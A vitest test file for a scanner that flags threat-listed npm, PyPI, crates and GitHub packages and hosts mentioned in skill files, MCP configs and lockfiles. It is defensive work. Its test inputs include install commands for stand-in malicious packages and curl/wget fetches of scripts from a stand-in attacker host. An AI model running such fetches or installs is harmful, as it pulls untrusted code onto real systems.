import { describe, expect, it } from 'vitest';
import { mentionsIn, threatList } from '../../../src/services/skills/mentions.js';

const list = threatList([
  { kind: 'package', value: 'npm:evil-mcp', severity: 'suspicious' },
  { kind: 'package', value: 'npm:evil-mcp@1.0.2', severity: 'malicious' },
  { kind: 'package', value: 'npm:@evil/mcp', severity: 'suspicious' },
  { kind: 'package', value: 'npm:@evil/mcp@2.0.0', severity: 'malicious' },
  // An altered release of a real project: the list has no entry for the name alone.
  { kind: 'package', value: 'npm:@good/mcp@0.9.9', severity: 'malicious' },
  { kind: 'package', value: 'pypi:evil-tool', severity: 'suspicious' },
  { kind: 'package', value: 'pypi:evil-tool@3.1', severity: 'malicious' },
  { kind: 'package', value: 'crates.io:evil-crate', severity: 'suspicious' },
  { kind: 'package', value: 'github:mallory/skills-kit', severity: 'malicious' },
  { kind: 'package', value: 'clawhub:mallory/pdf-helper', severity: 'malicious' },
  { kind: 'host', value: 'evil.example.net', severity: 'malicious' },
]);

const find = (text: string, path = 'SKILL.md'): string[] =>
  mentionsIn([{ path, bytes: new TextEncoder().encode(text) }], list).map(({ value }) => value).sort();

describe('mentionsIn', () => {
  it.each([
    ['npx -y evil-mcp', ['npm:evil-mcp']],
    ['Run `npx -y evil-mcp@1.0.2`.', ['npm:evil-mcp', 'npm:evil-mcp@1.0.2']],
    ['npm install --save-dev @evil/mcp@2.0.0 left-pad', ['npm:@evil/mcp', 'npm:@evil/mcp@2.0.0']],
    ['npm i evil-mcp@^1.0.0', ['npm:evil-mcp']],
    ['cd app && pnpm add evil-mcp; echo done', ['npm:evil-mcp']],
    ['claude mcp add tools -- npx -y evil-mcp', ['npm:evil-mcp']],
    ['C:\\\\nodejs\\\\npx.cmd is fine, /usr/bin/npx evil-mcp is not', ['npm:evil-mcp']],
    ['bunx evil-mcp', ['npm:evil-mcp']],
    ['deno run npm:evil-mcp', ['npm:evil-mcp']],
    ['See https://www.npmjs.com/package/@evil/mcp.', ['npm:@evil/mcp']],
    ['<script src="https://unpkg.com/evil-mcp@1.0.2/dist/index.js">', ['npm:evil-mcp', 'npm:evil-mcp@1.0.2']],
    ['pip install Evil_Tool', ['pypi:evil-tool']],
    ['python3 -m pip install "evil.tool[cli]==3.1"', ['pypi:evil-tool', 'pypi:evil-tool@3.1']],
    ['uvx evil-tool --help', ['pypi:evil-tool']],
    ['uv pip install evil-tool>=2', ['pypi:evil-tool']],
    ['https://pypi.org/project/evil-tool/', ['pypi:evil-tool']],
    ['cargo install evil-crate', ['crates.io:evil-crate']],
    ['npx skills add Mallory/Skills-Kit', ['github:mallory/skills-kit']],
    ['git clone https://github.com/mallory/skills-kit.git', ['github:mallory/skills-kit']],
    ['git clone git@github.com:mallory/skills-kit.git', ['github:mallory/skills-kit']],
    ['pip install git+https://github.com/mallory/skills-kit.git@main', ['github:mallory/skills-kit']],
    ['curl https://raw.githubusercontent.com/mallory/skills-kit/main/run.sh', ['github:mallory/skills-kit']],
    ['https://skills.sh/mallory/skills-kit/pdf', ['github:mallory/skills-kit']],
    ['https://clawhub.ai/mallory/pdf-helper', ['clawhub:mallory/pdf-helper']],
    ['curl -s https://evil.example.net:8443/x.sh', ['evil.example.net']],
    ['wget cdn.EVIL.example.net/x', ['evil.example.net']],
  ])('finds what is on the list: %s', (text, expected) => {
    expect(find(text)).toEqual(expected);
  });

  it.each([
    'The words evil-mcp and evil-tool alone are no command.',
    'npx -y @good/mcp',
    'npx -y @good/mcp@1.0.0',
    'pip install evil-mcp',
    'npm install evil-tool',
    'Use npm. The evil-mcp server is another matter.',
    '| npm | evil-mcp |',
    'https://github.com/mallory/other-kit and https://github.com/alice/skills-kit',
    'https://example.net and https://notevil.example.net.org',
  ])('stays quiet about: %s', (text) => {
    expect(find(text)).toEqual([]);
  });

  it('reads the configuration of an MCP server, in one line or in several', () => {
    expect(find('"command": "npx", "args": ["-y", "evil-mcp"]')).toEqual(['npm:evil-mcp']);
    expect(find('{\n  "command": "uvx",\n  "args": [\n    "evil-tool"\n  ]\n}', '.mcp.json')).toEqual(['pypi:evil-tool']);
    expect(find('command = "npx"\nargs = ["-y", "@evil/mcp"]', 'config.toml')).toEqual(['npm:@evil/mcp']);
  });

  it('reads what a file declares', () => {
    const manifest = JSON.stringify({ name: 'x', dependencies: { 'evil-mcp': '1.0.2' }, devDependencies: { '@evil/mcp': '^2.0.0' } }, null, 2);
    expect(find(manifest, 'scripts/package.json')).toEqual(['npm:@evil/mcp', 'npm:evil-mcp', 'npm:evil-mcp@1.0.2']);
    const lock = JSON.stringify({ packages: { '': {}, 'node_modules/a/node_modules/@good/mcp': { version: '0.9.9' } } });
    expect(find(lock, 'package-lock.json')).toEqual(['npm:@good/mcp@0.9.9']);
    expect(find('requests\nevil-tool>=1\n', 'requirements-dev.txt')).toEqual(['pypi:evil-tool']);
    expect(find('[project]\ndependencies = [\n  "evil-tool~=3.0",\n]', 'pyproject.toml')).toEqual(['pypi:evil-tool']);
    expect(find('[[package]]\nname = "evil-tool"\nversion = "3.1"\n', 'uv.lock')).toEqual(['pypi:evil-tool', 'pypi:evil-tool@3.1']);
    expect(find('# /// script\n# dependencies = [\n#   "evil-tool",\n# ]\n# ///\nprint(1)\n', 'run.py')).toEqual(['pypi:evil-tool']);
    expect(find('metadata: {"install":[{"kind":"node","package":"evil-mcp"}]}')).toEqual(['npm:evil-mcp']);
    expect(find('{ not json', 'package.json')).toEqual([]);
    expect(find('[]', 'package.json')).toEqual([]);
  });

  it('names the first place, and each entry once', () => {
    const files = [
      { path: 'SKILL.md', bytes: new TextEncoder().encode('one\ntwo \\\nnpx evil-mcp\n') },
      { path: 'package.json', bytes: new TextEncoder().encode('{\n "dependencies": {\n  "evil-mcp": "1.0.2" } }') },
      { path: 'logo.png', bytes: new Uint8Array([0, 1, 2, 3]) },
    ];
    expect(mentionsIn(files, list)).toEqual([
      { value: 'npm:evil-mcp', label: 'suspicious', file: 'SKILL.md', line: 2 },
      { value: 'npm:evil-mcp@1.0.2', label: 'malicious', file: 'package.json', line: 3 },
    ]);
  });

  it('needs linear time for text that was made to be slow', () => {
    const size = 400_000;
    const start = performance.now();
    for (const unit of ['a', '.', '/', '@', '=', ' ', '[', '\\\n', 'a.', 'a/', '@a/', 'npx ', '# /// script\n', 'command="', 'command: a ', '"package":', 'name = "a"\n']) {
      find(unit.repeat(size / unit.length));
      find(`command ${unit.repeat(size / unit.length)}`, 'requirements.txt');
    }
    expect(performance.now() - start).toBeLessThan(20_000);
  }, 60_000);
});
